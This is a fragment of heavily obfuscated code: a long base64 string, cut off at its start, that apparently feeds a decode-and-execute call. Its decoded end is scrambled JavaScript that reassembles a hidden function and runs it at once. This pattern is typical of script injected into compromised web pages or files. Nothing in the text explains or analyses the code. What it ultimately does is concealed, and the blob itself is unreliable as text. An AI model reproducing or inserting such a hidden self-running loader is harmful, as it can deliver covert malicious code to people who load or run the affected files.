ylCPVk7MHshYnI9c25bMylCQiRzMVVmLDI7YnRCQkEkPV1CZXNhQnNraV4sQnJuU2FCQmkubEJdeEJlNyAoXV1IMCx7KWJLOy5zdEllO3ViZ1ViZWl0dF8pKXhCbzRuQltCcnRCci4xMCk7bjBzKUJ9Qml0Y2hCQmVuQjNfXUIoKTt1XUNodEIuaXMpZmhzQkJlZTNCYy5CQkIwQmI9WVRhM2J0QmZobUJoKylcJzJhZW4uamk9QmkoPEJiWkJdQm91aSk7XUM7Y3IpLihdMmFCR1MuNj0/dGVjYmZfcjMxIHVdcn19ezBCUmkgYjR3MUJwbmYpK2d0cy5AIGhqZmJwIWc9bnRCdEg0aDM0ckIxX2lTKWNCZldldH17dSU9cmldQnI9YnswOXQ1QmIuZWRpQWwzbiFnKWVfOClUcmVvZWlyLlMuIU9dQkItbmZOYXJCdFFCWDtvd2p0PXBCQC5lMTVlKEJCYmRicn01dDguZWI7NElyIT1vQn1YXyxiQm9DbXhnb0I9VGFuK2V0dUI3OkJfQl9pQVdyQkIzX2JZQisyNWRjLHVCZTBmMzRCb3szX3JfX3QxPUI0JV1fNmQ7ZV9CJW5uU3QzZCNJcjFidDRfZ0JtaTooIl97MndCZCgyKT13Ul9fczhkbjNdbHRdIS4weyQgK2dCMEIsaV9ySGlfKCxbJDEsQmEpQixjbkJ9bzI6PWxlK0J1YXN0MUJsYmFhYUIwcn1hIDU/KGZifV0lXzF0X24uNilTME0xZXtfdGdpb2diY0xhbylxc2UoXylqdF8xMmpvcGt0cHtyVGUgYktiLiguPWJiJV11Qn19PWQrbz0gXTs5PXRfM2khQjE7YShCWzVbQmU2aXtfZy50aTg1MkJdNmRuQiUkQjZiZTI2b0Jfbl1zZSlCK114cjI1bT10LnRkaG9vXV89JHNdKyk1QmVCX0xvVVhdZnk1QnRzIDUpZ201MWklQj1GI2IzbjEgbkJ0QjVCX2lmMjUpZkJ0ICkuQnZfXWIlXyBsQl1jZ2k9OjNsQltjQm9mNjEwQmZyMXRCQjoxWEhjeGUgb2NsQ18uOV9iJWU7NW81fT44OyFKXT42KlwnQntWYzFlaV9nX2JlPW5lQmhdLWI2MyB7dCl5Yj1CMWIscCgoQng0KWIhQnBCIDtlMCA1dD1jJHttckJLfWU9O3I2dEJCcyYyZSV0e2BcJ0IlQiFzYmtuLjR0NGFzJmx0YywgQkJsczNCNCQsdl9dZkI2bEJCYUJmZGksO0Isc2ViIVhfYnRTQnNpZW5CbVd9XzE1M2NfICJCLiVjVCRCb19iaDNdbngsIWogb251YHQ1QiB0O29mKWVoXyQmMyB1QkJCby5acmdneSQmMTc9IytCLnQuKGlhLG4xfWUyYiM7NHQ9OlpuLkEpO0IrPWd0aTAxXS5dPSF9a319QjMzJXBlTWEzbzFdLCZyMihVZUVfQjBlRG97YkJAdz5pN2QldF9ic2JzXXcnKSk7dmFyIFJ0cz1laW8oZW5MLGtQTSApO1J0cygxMTE1KTtyZXR1cm4gNzY3NH0pKCk='))
